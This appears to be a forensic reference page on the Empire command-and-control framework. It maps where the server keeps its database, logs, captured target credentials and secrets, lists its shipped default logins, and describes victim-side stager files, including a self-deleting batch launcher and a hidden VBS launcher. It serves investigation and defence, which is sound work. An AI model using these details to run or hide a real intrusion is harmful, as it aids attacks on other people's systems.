# Empire

Empire is an open-source command-and-control (C2) framework in Python, published by BC Security
under the BSD 3-Clause license. A C2 framework is the server an attacker or red team uses to
control programs it has planted on compromised hosts. Empire's server (FastAPI with a SQLAlchemy
database) is driven through its web console, Starkiller, or its REST API; the old command-line
client was removed in 6.0.0. Its planted programs are called agents (PowerShell, Python, C# and
Go), started by a short command called a launcher, which is packaged by a stager (a file such as
a `.bat` or `.hta` that runs the launcher). Agents call back to a listener, the server component
that waits for their requests. No AI or MCP (Model Context Protocol) surface was found in the
source.

## Source and evidence

No real install. Every claim rests on source at
[BC-SECURITY/Empire `51d6a6a`](https://github.com/BC-SECURITY/Empire/commit/51d6a6a59c6b596b11acf8d305887c58c89b9a2e)
(2026-11-18, the merge of release 7.1.0; tag `v7.1.0` names this commit and the default branch
is not ahead of it), read with `git grep` and `git show` only. Nothing was installed, built or
run. The clone has no submodules at this commit, and holds no agent instruction files
(`CLAUDE.md`, `AGENTS.md`, `.claude/`, `.mcp.json`); `docs/starkiller/agents.md` is a user-guide
page about C2 agents.

Earlier layouts were read from raw files at the commits the release tags name:
[`2765c6a`](https://github.com/BC-SECURITY/Empire/commit/2765c6a2663a95d8513ee6bf3e19fb294469198f)
(`v5.12.2`),
[`1b7b2a5`](https://github.com/BC-SECURITY/Empire/commit/1b7b2a586ee605bfe417a047fe0af6bebc0395ab)
(`v6.0.0`),
[`ca5b774`](https://github.com/BC-SECURITY/Empire/commit/ca5b77497f82011646422c38dfe67b9b8ebdd85f)
(`v6.7.1`) and
[`33e2b4b`](https://github.com/BC-SECURITY/Empire/commit/33e2b4bbd0f31308a63d889fd96d8c8fe9c2c12f)
(`v7.0.2`). The tag `v7.0.0` was not listed by the remote and was not read.

The macOS and Windows folder names come from the
[platformdirs API reference](https://platformdirs.readthedocs.io/en/latest/api.html) (fetched
2026-12-13), which documents the latest platformdirs release; Empire pins 4.10.0
([poetry.lock](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/poetry.lock#L1097-L1098),
[pyproject.toml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/pyproject.toml#L55)),
whose source was not read. The Starkiller web console is a separate repository that the server
clones at run time; it was not read.

## Operator host

### Server and client state

Empire 7.x computes its config, data and cache folders with platformdirs, the app name `empire` and
`appauthor=False`
([paths.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/paths.py#L51-L60),
[config_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/config_manager.py#L47-L56)).
The module's own note says they are distinct only on Linux: on macOS and Windows the config
and data folders are one folder, and on Windows the cache sits inside it
([paths.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/paths.py#L10-L17)).

| Folder | Linux | macOS | Windows |
| --- | --- | --- | --- |
| Config | `~/.config/empire` | `~/Library/Application Support/empire` | `%USERPROFILE%\AppData\Local\empire` |
| Data | `~/.local/share/empire` | `~/Library/Application Support/empire` | `%USERPROFILE%\AppData\Local\empire` |
| Cache | `~/.cache/empire` | `~/Library/Caches/empire` | `%USERPROFILE%\AppData\Local\empire\Cache` |

The Linux column is Empire's own
([server.md](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/docs/quickstart/server.md#L33-L44));
the macOS cache is named in Empire's source
([config_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/config_manager.py#L175-L179));
the rest follow the platformdirs reference above with the author folder left out.

What the folders hold (`<data>` is the data folder):

| Path | Holds | Source |
| --- | --- | --- |
| `<config>/config.yaml` | the base settings, copied from the shipped template on first start | [config_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/config_manager.py#L401-L402) |
| `<config>/config.user.yaml` | the operator's overrides, read ahead of the base file | [config_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/config_manager.py#L303-L321) |
| `<data>/empire.db`, with `-wal` and `-shm` | the SQLite database, only when `database.use` is `sqlite`; journal mode WAL (write-ahead log) | [config.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/config.yaml#L29-L30), [base.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/db/base.py#L38-L43) |
| `<data>/logs/empire_server.log`, `<data>/logs/listener_<name>.log` | server and per-listener logs, with rotated copies `.1` to `.5` | [log_util.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/utils/log_util.py#L34-L56) |
| `<data>/downloads/<session id>/agent.log` | one running log per agent | [agent_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/agent_service.py#L265-L288) |
| `<data>/downloads/<session id>/...` | files an agent sent back, at the path it sent with `\` turned into `/`; `keystrokes.txt` from the keylogger; module output named `<hostname>_<YYYY-MM-DD_HH-MM-SS>.<ext>` | [agent_communication_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/agent_communication_service.py#L182-L204), [:1593-1614](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/agent_communication_service.py#L1593-L1614), [:1564-1566](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/agent_communication_service.py#L1564-L1566) |
| `<data>/downloads/uploads/<username>/`, `uploads/user/<username>/`, `uploads_system/` | files an operator uploaded, text uploads, and uploads with no user (listener autorun tasks) | [download_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/download_service.py#L135-L136), [:164-169](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/download_service.py#L164-L169) |
| `<data>/downloads/generated-stagers/`, `generated-modules/`, `http_hop/` | stager files the server generated (named by their `OutFile` option), module output files, and files for the `http_hop` listener | [stager_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/stager_service.py#L189-L194), [module_util.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/utils/module_util.py#L65), [http_hop/listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http_hop/listener.py#L27) |
| `<data>/cert/empire-priv.key`, `<data>/cert/empire-chain.pem` | the self-signed TLS key and certificate, made at start when either is missing | [config_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/config_manager.py#L61), [server.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/server.py#L126-L142) |
| `<data>/backups/` | `empire.db.<YYYYmmdd_HHMMSS>` or `empire_mysql.<stamp>.sql`, made before an update | [base.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/db/base.py#L305-L337) |
| `<data>/starkiller/<ref>/`, `<data>/empire-compiler/`, `<data>/plugin-registries/<name>/<ref>/`, `<data>/plugins/marketplace/`, `<data>/obfuscated_module_source/` | the cloned web console, a downloaded .NET compiler, plugin registries and installed plugins, obfuscated module copies; large and fetched again when missing | [data_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/data_manager.py#L147-L151), [:506](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/data_manager.py#L506), [:871](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/data_manager.py#L871), [plugin_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/plugin_service.py#L58), [module_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/module_service.py#L90) |
| `<cache>/go-build/` | the Go build cache used when a Go agent is built | [go.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/go.py#L113-L119) |
| `<data>/debug/last_task.txt` | the input of the last task, only when `debug.last_task.enabled` is set (off by default) | [config.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/config.yaml#L89-L92), [agent_task_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/agent_task_service.py#L746-L751) |

A relative path in the settings is placed under the data folder and an absolute one is used as
given
([config_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/config_manager.py#L64-L72)),
so a changed `directories.downloads` moves all of `downloads/`, agent logs included.

The shipped `config.yaml` selects MySQL (`use: mysql`), while the code's default when the key is
absent is SQLite
([config.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/config.yaml#L18-L19),
[config_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/config_manager.py#L164)).
The Docker image rewrites the shipped file to SQLite at build time
([Dockerfile](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/Dockerfile#L95)).
A MySQL database lives in the MySQL server's own data folder, outside every folder above.

The database tables an investigator reads first, from the SQLAlchemy models
([models.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/db/models.py#L219-L546)):

| Table | Key columns |
| --- | --- |
| `agents` | `session_id` (key), `name`, `listener`, `language`, `hostname`, `username`, `internal_ip`, `external_ip`, `process_name`, `process_id`, `high_integrity`, `os_details`, `session_key`, `nonce`, `firstseen_time`, `parent`, `archived` |
| `agent_checkins` | `agent_id`, `checkin_time`: one row per check-in |
| `agent_tasks` | `id` with `agent_id` (key), `input`, `input_full`, `output`, `original_output`, `user_id`, `module_name`, `module_options` (JSON), `task_name`, `status` (`queued`, `pulled`, `completed`, `error`, `continuous`), `created_at`, `updated_at` |
| `credentials` | `credtype`, `domain`, `username`, `password`, `host`, `os`, `sid`, `notes`, `created_at` |
| `downloads` | `location`, `filename`, `size`, `created_at` |
| `listeners` | `name`, `module`, `host_address`, `options` (JSON), `created_at` |
| `users` | `username`, `hashed_password`, `api_token`, `admin`, `created_at` |
| `chat_messages` | `user_id`, `username` (a copy kept when the user is renamed or removed), `message`, `created_at` |
| `config` | `staging_key`, `jwt_secret_key` |

Every database time column is a time-zone-aware UTC value
([utc_datetime.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/db/utc_datetime.py#L38-L39)).
Operator chat has no retention and lasts as long as the database
([chat.md](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/docs/starkiller/chat.md#L13-L15)).

What a reset leaves: `server --reset` drops the database (`DROP DATABASE` on MySQL, removal of
the SQLite main file) and leaves the settings, downloads, logs and `agent.log` files
([base.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/db/base.py#L63-L73));
whether the SQLite `-wal` and `-shm` files remain was not determined. `--clean` also deletes the
config, data and cache folders
([server.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/server.py#L26-L30)).
Agents are archived rather than deleted
([agent_communication_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/agent_communication_service.py#L282-L288)).

The operator interface is the REST API and Starkiller, both served by the server on port 1337 of
every address by default
([config.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/config.yaml#L7-L10)).
What Starkiller keeps in the browser was not read.

Earlier releases kept state elsewhere:

| Release | Where state lives | Source |
| --- | --- | --- |
| 5.12.2 | settings copied to `~/.empire/server/config.yaml` and the client's to `~/.empire/client/config.yaml`; data at paths relative to the working folder (`empire/server/downloads/`, `empire/server/downloads/logs/`, `empire/server/data/empire.db`, certificates under `empire/server/data/`); a path that is not writable is rewritten under `~/.empire/` | [config_manager.py](https://github.com/BC-SECURITY/Empire/blob/2765c6a2663a95d8513ee6bf3e19fb294469198f/empire/config_manager.py#L10-L15), [:90-102](https://github.com/BC-SECURITY/Empire/blob/2765c6a2663a95d8513ee6bf3e19fb294469198f/empire/config_manager.py#L90-L102), [config.yaml](https://github.com/BC-SECURITY/Empire/blob/2765c6a2663a95d8513ee6bf3e19fb294469198f/empire/server/config.yaml#L59-L64), [core/config.py](https://github.com/BC-SECURITY/Empire/blob/2765c6a2663a95d8513ee6bf3e19fb294469198f/empire/server/core/config.py#L13-L19) |
| 6.0.0 to 6.7.1 | `~/.config/empire` and `~/.local/share/empire` built from the home folder on every system, so the Linux names also appear under a macOS or Windows profile; in 6.7.1 the Go cache is `.cache` under the data folder | [6.0.0 config_manager.py](https://github.com/BC-SECURITY/Empire/blob/1b7b2a586ee605bfe417a047fe0af6bebc0395ab/empire/server/core/config/config_manager.py#L219-L224), [6.7.1 config_manager.py](https://github.com/BC-SECURITY/Empire/blob/ca5b77497f82011646422c38dfe67b9b8ebdd85f/empire/server/core/config/config_manager.py#L134-L138), [:329-331](https://github.com/BC-SECURITY/Empire/blob/ca5b77497f82011646422c38dfe67b9b8ebdd85f/empire/server/core/config/config_manager.py#L329-L331) |
| 7.0.2 and later | platformdirs, as above | [7.0.2 paths.py](https://github.com/BC-SECURITY/Empire/blob/33e2b4bbd0f31308a63d889fd96d8c8fe9c2c12f/empire/server/core/config/paths.py#L51-L60) |

The changelog dates the move out of the install folder to 6.0.0 and the platformdirs change to
7.0.0
([CHANGELOG.md](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/CHANGELOG.md#L759),
[CHANGELOG.md](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/CHANGELOG.md#L207)).
A macOS or Windows host upgraded from 6.x can therefore hold data in both the old and the new
folder. The documentation still describes a `~/.empire` fallback for paths that are not
writable
([server.md](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/docs/quickstart/server.md#L5)),
but the 7.1.0 code holds no such fallback; that line describes 5.x.

`./ps-empire server` starts the server through `sudo -E`, while `setup` and `update` run as the
user
([ps-empire](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/ps-empire#L149-L156)).
When it runs as root the server hands its folders back to `SUDO_USER`
([file_util.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/utils/file_util.py#L10-L23)).
Which home the folders land in under `sudo -E` depends on the host's sudo settings and was not
determined.

Docker: the image sets `WORKDIR /empire`, has no `USER` or `VOLUME` line, and starts
`./ps-empire -f server`
([Dockerfile](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/Dockerfile#L84-L103)),
so by inference the folders sit under `/root` inside the container. The documented way to keep
storage is an unnamed volume on `/empire`, `docker create -v /empire --name data`, used with
`--volumes-from data`
([installation/README.md](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/docs/quickstart/installation/README.md#L84-L87)).
`/empire` holds the code, not the data folder, so the source does not show that recipe keeping
the database or logs; this was not tested. The only Compose file is a test file whose named
volume `db` (no `name:` line, so Compose prefixes it with the project name) holds a MySQL test
database at `/var/lib/mysql`
([.github/docker-compose.yml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/.github/docker-compose.yml#L27-L39)).

### AI and MCP surfaces

None found. A search of the whole tree for `openai`, `anthropic`, `langchain`, `llm`, `ollama`,
`model context protocol` and `mcp` found only plugin-development pages warning that a plugin
must not be named like the Python package `mcp`
([README.md](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/docs/plugins/development/README.md#L51))
and matches inside binary files. The plugin marketplace installs plugins from a separate
registry repository
([config.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/config.yaml#L68-L73)),
which was not read; an AI plugin there would not appear in this clone.

### Credentials and secrets

- The shipped `config.yaml` holds the MySQL login `empire_user` / `empire_password` and the first
  Empire login `empireadmin` / `password123`
  ([config.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/config.yaml#L18-L33)).
  Real values may be in `config.user.yaml` or in `EMPIRE_*` environment variables.
- The database holds `users.hashed_password` and `users.api_token`, `config.staging_key` and
  `config.jwt_secret_key`, `agents.session_key` and `agents.nonce`, and `credentials.password`,
  the passwords and hashes taken from targets, in plain text
  ([models.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/db/models.py#L219-L233),
  [:436-440](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/db/models.py#L436-L440),
  [:456-471](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/db/models.py#L456-L471),
  [:326-327](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/db/models.py#L326-L327)).
- The staging key (the shared secret an agent uses for its first exchange with a listener) comes
  from the `STAGING_KEY` environment variable or the settings, or else is generated as 32 random
  letters and digits
  ([defaults.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/db/defaults.py#L97-L122)).
- `<data>/cert/empire-priv.key` is the TLS private key.
- The 5.x client settings, `~/.empire/client/config.yaml`, hold the server's user name and
  password.
- `GITHUB_TOKEN` or `GH_TOKEN`, when set, is sent to the GitHub API as a bearer token
  ([data_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/data_manager.py#L235-L239)).
- Identity values: agent session ids are 8 characters from `A-Z0-9`
  ([agent_communication_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/agent_communication_service.py#L1643-L1646))
  and name the folders under `downloads/`; operator user names name the folders under
  `uploads/`; target host names start saved module output file names.

### Relocation

| Method | Name | Moves | Replaces | Source |
| --- | --- | --- | --- | --- |
| Environment variables read by platformdirs | `XDG_CONFIG_HOME`, `XDG_DATA_HOME`, `XDG_CACHE_HOME` | the config, data and cache folders on Linux | `~/.config/empire`, `~/.local/share/empire`, `~/.cache/empire` | [paths.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/paths.py#L11-L12) |
| Environment variables | `EMPIRE_<SECTION>__<KEY>`, such as `EMPIRE_DIRECTORIES__DOWNLOADS`, `EMPIRE_DIRECTORIES__CACHE`, `EMPIRE_DATABASE__SQLITE__LOCATION` | any setting, ahead of both config files; names ignore case | `<data>/downloads`, the cache folder, `<data>/empire.db` | [config_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/config_manager.py#L257-L263), [:297-301](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/config_manager.py#L297-L301) |
| Environment variable | `DATABASE_USE` | the database backend, when `EMPIRE_DATABASE__USE` is not set | `database.use` | [config_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/config_manager.py#L265-L282) |
| Settings keys | `directories.downloads`, `directories.cache`, `database.sqlite.location`, `database.use` and the `database.mysql` keys | downloads and agent logs, the Go cache, the SQLite file, or a MySQL server in its place | the same defaults | [config.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/config.yaml#L18-L30), [:74-80](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/config.yaml#L74-L80) |
| Settings key | `starkiller.directory` | a prebuilt web console used in place of the clone | `<data>/starkiller/<ref>/` | [data_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/data_manager.py#L120-L151) |
| Command-line flag | `--config <file>` | the base settings file; `config.user.yaml` is then read beside it; the data folder does not move | `<config>/config.yaml` | [config_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/config_manager.py#L349-L361) |
| Environment variables (tests) | `TEST_MODE`, `PYTEST_XDIST_WORKER` | the app name becomes `empire-test`, with a `worker-<id>` folder per test worker | the `empire` folders | [config_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/config_manager.py#L47-L55) |

Nothing is placed relative to the working folder in 7.1.0: shipped files are found from the
package's own location
([paths.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/paths.py#L30-L37)).
The documentation lists a `.env` file as a source
([server.md](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/docs/quickstart/server.md#L23-L27)),
and the settings class includes the dotenv source, but its settings name no `env_file`, so the
source does not show any `.env` file being read. The value in effect is found in the account's
shell startup files, a systemd unit, a `docker run -e` line, shell history, or the config files.

### Logs and temp files

- **`agent.log`**: each write appends a blank line, the server's local time as
  `YYYY-MM-DD HH:MM:SS` (no time zone, whole seconds) followed by ` : `, then the text
  ([agent_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/agent_service.py#L280-L288),
  [helpers.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/common/helpers.py#L583-L587)).
  The text is agent output and lines such as `Tasked <session id> to run <task name>`
  ([agent_task_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/agent_task_service.py#L676-L678));
  the task's full input is in `agent_tasks.input`. The file is never rotated and is written even
  with file logging off
  ([logging.md](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/docs/settings/logging.md#L79-L80)).
- **Server and listener logs** use the format
  `%(asctime)s [%(filename)s:%(lineno)d] [%(levelname)s]: %(message)s`, with Python's default
  time form (`YYYY-MM-DD HH:MM:SS,mmm`, local time); the server file takes every level and each
  listener file takes debug and above
  ([log_util.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/utils/log_util.py#L7),
  [:59-101](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/utils/log_util.py#L59-L101)).
  An `http` listener's log has a line per request with the client address, and the raw routing
  cookie when one is sent
  ([listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L856-L893)).
  Files roll over at 10 MiB with five copies kept, and the oldest is deleted
  ([config.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/config.yaml#L81-L88),
  [logging.md](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/docs/settings/logging.md#L54-L60)).

Temporary files on the server host, in the system temp folder unless named otherwise:

| Name | Content | Removed | Source |
| --- | --- | --- | --- |
| `<task>_<6 letters>.exe` | a built Go agent, moved out of a temporary build folder | the build folder is removed; removal of the file itself was not found | [go.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/go.py#L127-L134), [:210-212](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/go.py#L210-L212) |
| `gopire-failed-main-*.go` | the rendered source of a failed Go build | kept on purpose | [go.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/go.py#L168-L178) |
| a random name | the .NET compiler's output | made with `delete=False`; removal not read | [dotnet.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/dotnet.py#L68-L71), [:138-141](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/dotnet.py#L138-L141) |
| `*.cnf`, mode 0600 | the MySQL password for a backup run | removed when the backup ends | [base.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/db/base.py#L341-L353), [:397-399](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/db/base.py#L397-L399) |
| `empire-launcher-*` folder | a macOS application launcher being built | removed at the end | [stager_generation_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/stager_generation_service.py#L919), [:1005](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/stager_generation_service.py#L1005) |
| a folder named after a plugin archive | a downloaded plugin | not read | [plugin_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/plugin_service.py#L304-L306) |
| `<data>/empire-compiler/.partial/<random>` | compiler download scratch | removed when the download ends | [data_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/data_manager.py#L406-L410) |

A run that stops partway leaves the Go and .NET outputs above. How long the temp folder keeps
them is in [Temp directories](../offensive-frameworks.md#temp-directories).

No telemetry was found: a search for `telemetry`, `posthog`, `sentry` and `analytics` finds only
the .NET setting `DOTNET_CLI_TELEMETRY_OPTOUT=1` in the image
([Dockerfile](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/Dockerfile#L17)).
The server does reach GitHub, with the user agent
`Empire-Server (+https://github.com/BC-SECURITY/Empire)`, for the compiler release, the
Starkiller clone and the plugin registries
([data_manager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/data_manager.py#L210),
[:268](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/config/data_manager.py#L268),
[config.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/config.yaml#L58-L73)).

## Victim host

Every value below is a default the operator can change in the named option, in Starkiller or
through the API, before generating a launcher or running a module. The PowerShell and Python
agents run in memory inside the process that started them; files come from stagers and modules.

### Files written

Stager files, each the default of the stager's `OutFile` option, written wherever the operator
delivers them:

| Stager | Default file | What it holds | Source |
| --- | --- | --- | --- |
| `windows/launcher_bat` | `launcher.bat` | `@echo off`, `start /B <launcher>`; with the `Delete` option on (the default) it ends `timeout /t 1 > nul` and `del "%~f0"`, deleting itself | [launcher_bat.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/launcher_bat.py#L35-L44), [:139-153](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/launcher_bat.py#L139-L153) |
| `windows/launcher_vbs` | `launcher.vbs` | a `WScript.Shell` object that runs the launcher hidden (`objShell.Run command,0`) | [launcher_vbs.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/launcher_vbs.py#L37-L40), [:111-115](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/launcher_vbs.py#L111-L115) |
